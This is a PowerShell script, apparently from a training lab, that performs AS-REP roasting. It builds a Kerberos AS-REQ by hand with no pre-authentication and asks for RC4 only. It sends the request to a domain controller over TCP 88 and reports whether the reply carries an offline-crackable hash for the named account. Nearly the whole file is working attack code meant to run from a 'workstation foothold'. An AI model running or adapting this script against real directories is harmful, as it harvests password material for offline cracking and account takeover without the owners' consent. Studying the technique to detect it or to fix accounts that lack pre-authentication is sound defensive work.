<#
  AS-REP roaster: ask a KDC for a TGT for an account that has "Do not require Kerberos pre-authentication"
  set, with no pre-auth of our own. The KDC answers with an AS-REP whose enc-part is encrypted with the
  account's own key (derived from its password) - crackable offline. Only the account NAME is needed; no
  credential is ever sent. Pure PowerShell + .NET sockets, so it runs on a plain workstation foothold.

  Requests RC4-HMAC (etype 23) only, so the enc-part comes back as an $krb5asrep$23$ hash.

  Returns an object describing the reply (MsgType 11 = AS-REP, 30 = KRB-ERROR). The roastable bytes are
  on the wire; the lesson's cracker lifts them from the capture, so this script prints no secret.

  .\Invoke-AsRepRoast.ps1 -User svc-asrep -Realm CORP.LAB -Kdc 192.168.50.10
#>
param(
  [Parameter(Mandatory)][string]$User,
  [Parameter(Mandatory)][string]$Realm,
  [Parameter(Mandatory)][string]$Kdc,
  [int]$Port = 88
)

function New-Der([byte]$Tag, [byte[]]$Body) {
  $len = $Body.Length
  if ($len -lt 0x80) { $lenBytes = [byte[]]@($len) }
  else {
    $tmp = @(); $v = $len
    while ($v -gt 0) { $tmp = , [byte]($v -band 0xff) + $tmp; $v = [math]::Floor($v / 256) }
    $lenBytes = [byte[]](@([byte](0x80 -bor $tmp.Length)) + $tmp)
  }
  return [byte[]](@($Tag) + $lenBytes + $Body)
}
function Der-Int([int]$N) {
  $b = @(); $v = $N
  do { $b = , [byte]($v -band 0xff) + $b; $v = [math]::Floor($v / 256) } while ($v -gt 0)
  if ($b[0] -band 0x80) { $b = , [byte]0 + $b }
  return New-Der 0x02 ([byte[]]$b)
}
function Der-Str([string]$S)  { return New-Der 0x1b ([System.Text.Encoding]::ASCII.GetBytes($S)) }
function Der-Time([string]$S) { return New-Der 0x18 ([System.Text.Encoding]::ASCII.GetBytes($S)) }
function Der-Seq([byte[]]$B)  { return New-Der 0x30 $B }
function Der-Ctx([int]$N, [byte[]]$B) { return New-Der ([byte](0xa0 -bor $N)) $B }
function Der-Bit([byte[]]$Bytes) { return New-Der 0x03 ([byte[]](@([byte]0) + $Bytes)) }
function Der-Principal([int]$Nt, [string[]]$Parts) {
  $names = @(); foreach ($p in $Parts) { $names += Der-Str $p }
  return Der-Seq ([byte[]]((Der-Ctx 0 (Der-Int $Nt)) + (Der-Ctx 1 (Der-Seq ([byte[]]$names)))))
}

# KDC-REQ-BODY: kdc-options, cname, realm, sname=krbtgt/REALM, till, nonce, etype=RC4 (no padata at all)
$body = Der-Seq ([byte[]](
  (Der-Ctx 0 (Der-Bit ([byte[]]@(0x40, 0x81, 0x00, 0x10)))) +   # forwardable, renewable, renewable-ok
  (Der-Ctx 1 (Der-Principal 1 @($User))) +
  (Der-Ctx 2 (Der-Str $Realm)) +
  (Der-Ctx 3 (Der-Principal 2 @('krbtgt', $Realm))) +
  (Der-Ctx 5 (Der-Time '20370913024805Z')) +
  (Der-Ctx 7 (Der-Int (Get-Random -Minimum 1 -Maximum 2147483647))) +
  (Der-Ctx 8 (Der-Seq (Der-Int 23)))
))
$kdcReq = Der-Seq ([byte[]]((Der-Ctx 1 (Der-Int 5)) + (Der-Ctx 2 (Der-Int 10)) + (Der-Ctx 4 $body)))
$asReq  = New-Der 0x6a $kdcReq     # [APPLICATION 10] AS-REQ

# TCP 88: 4-byte big-endian record mark, then the message
$len = $asReq.Length
$rec = [byte[]]@((($len -shr 24) -band 0xff), (($len -shr 16) -band 0xff), (($len -shr 8) -band 0xff), ($len -band 0xff))
$tcp = New-Object System.Net.Sockets.TcpClient($Kdc, $Port)
$ns  = $tcp.GetStream()
$out = [byte[]]($rec + $asReq)
$ns.Write($out, 0, $out.Length)

$hdr = New-Object byte[] 4; $read = 0
while ($read -lt 4) { $n = $ns.Read($hdr, $read, 4 - $read); if ($n -le 0) { break }; $read += $n }
$respLen = ($hdr[0] -shl 24) -bor ($hdr[1] -shl 16) -bor ($hdr[2] -shl 8) -bor $hdr[3]
$resp = New-Object byte[] $respLen; $read = 0
while ($read -lt $respLen) { $n = $ns.Read($resp, $read, $respLen - $read); if ($n -le 0) { break }; $read += $n }
$ns.Close(); $tcp.Close()

# [APPLICATION 11] AS-REP -> tag 0x6b; [APPLICATION 30] KRB-ERROR -> tag 0x7e
$appTag = $resp[0]
$msgType = switch ($appTag) { 0x6b { 11 } 0x7e { 30 } default { -1 } }
[pscustomobject]@{
  User     = $User
  MsgType  = $msgType
  Reply    = switch ($msgType) { 11 { 'AS-REP (roastable)' } 30 { 'KRB-ERROR' } default { "unknown tag 0x{0:x2}" -f $appTag } }
  RespLen  = $respLen
}
